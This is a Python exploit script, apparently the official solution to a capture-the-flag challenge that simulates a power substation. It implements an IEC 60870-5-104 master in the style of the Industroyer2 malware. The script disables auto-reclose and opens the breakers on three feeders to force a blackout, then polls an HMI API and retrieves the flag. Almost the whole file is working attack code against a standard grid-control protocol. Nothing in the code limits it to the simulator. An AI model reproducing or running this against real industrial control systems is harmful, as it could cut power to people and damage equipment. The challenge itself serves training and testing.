#!/usr/bin/env python3
"""
PoC for Kyiv-North Substation (staff / authorized-testing only; scoped to
the challenge simulator). Hand-rolled IEC 60870-5-104 master, stdlib only.

Usage: python3 exploit.py <host> [iec104_port=2404] [http_port=8190]

Industroyer2-style: recover the ASDU/CA (165, from the handout config),
STARTDT, then for each of the three feeders DISABLE auto-reclose
(C_SC_NA_1, select-before-execute) and OPEN the breaker (C_DC_NA_1, SBO).
With AR disabled the breakers stay open, the 10 kV bus goes to 0 MW, and
after 30 s the blackout scorer releases the flag.
"""
import json
import socket
import struct
import os
import sys
import time
import urllib.request

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2404
HTTP = int(sys.argv[3]) if len(sys.argv) > 3 else 8190
CA = 165

C_SC, C_DC, C_IC = 45, 46, 100


class Master:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=5)
        self.vs = self.vr = 0

    def _u(self, ctrl):
        self.s.sendall(bytes([0x68, 0x04, ctrl, 0, 0, 0]))
        self._drain(0.3)

    def startdt(self):
        self._u(0x07)

    def send_i(self, type_id, cot, ioa, info):
        vsq = 0x01
        asdu = bytes([type_id, vsq, cot & 0xFF, 0, CA & 0xFF, (CA >> 8) & 0xFF,
                      ioa & 0xFF, (ioa >> 8) & 0xFF, (ioa >> 16) & 0xFF]) + info
        frame = bytes([0x68, len(asdu) + 4, (self.vs << 1) & 0xFF, (self.vs >> 7) & 0xFF,
                       (self.vr << 1) & 0xFF, (self.vr >> 7) & 0xFF]) + asdu
        self.vs = (self.vs + 1) & 0x7FFF
        time.sleep(0.3)  # stay under the RTU rate gate
        self.s.sendall(frame)
        return self._drain(0.6)

    def _drain(self, timeout):
        self.s.settimeout(timeout)
        frames = []
        try:
            while True:
                hdr = self._recvn(2)
                if not hdr:
                    break
                rest = self._recvn(hdr[1])
                if rest[0] & 0x01 == 0:  # I-format: count it for vr
                    self.vr = (self.vr + 1) & 0x7FFF
                    frames.append(rest[4:])
        except socket.timeout:
            pass
        return frames

    def _recvn(self, n):
        buf = b""
        while len(buf) < n:
            c = self.s.recv(n - len(buf))
            if not c:
                return buf
            buf += c
        return buf

    def dc(self, ioa, dcs, select):
        qual = (0x80 if select else 0) | (dcs & 0x03)
        return self.send_i(C_DC, 6, ioa, bytes([qual]))

    def sc(self, ioa, scs, select):
        qual = (0x80 if select else 0) | (scs & 0x01)
        return self.send_i(C_SC, 6, ioa, bytes([qual]))


def http(path, method="GET"):
    req = urllib.request.Request(f"http://{HOST}:{HTTP}{path}", method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        return json.loads(e.read())


def main():
    m = Master(HOST, PORT)
    m.startdt()
    m.send_i(C_IC, 6, 0, bytes([0x14]))  # general interrogation
    print("[*] STARTDT + interrogation done; ASDU/CA =", CA)

    _b = 1000 + int(os.environ["CODE"]) % 20
    feeders = [(1011, _b), (1012, _b + 1), (1013, _b + 2)]
    for cb, ar in feeders:
        m.sc(ar, 0, select=True)   # select AR-disable
        m.sc(ar, 0, select=False)  # execute AR-disable
        m.dc(cb, 1, select=True)   # select OPEN
        m.dc(cb, 1, select=False)  # execute OPEN
        print(f"[+] feeder breaker {cb}: AR disabled + OPEN issued")

    print("[*] waiting for blackout hold (30 s)...")
    while True:
        d = http("/api/hmi")
        sc = d["scorer"]
        print(f"    served={d['served_load_mw']} MW breakers={d['breakers']} hold={sc['hold_s']}/30")
        if sc["solved"]:
            break
        time.sleep(3)

    print("[+] FLAG:", http("/api/flag").get("flag"))


if __name__ == "__main__":
    main()
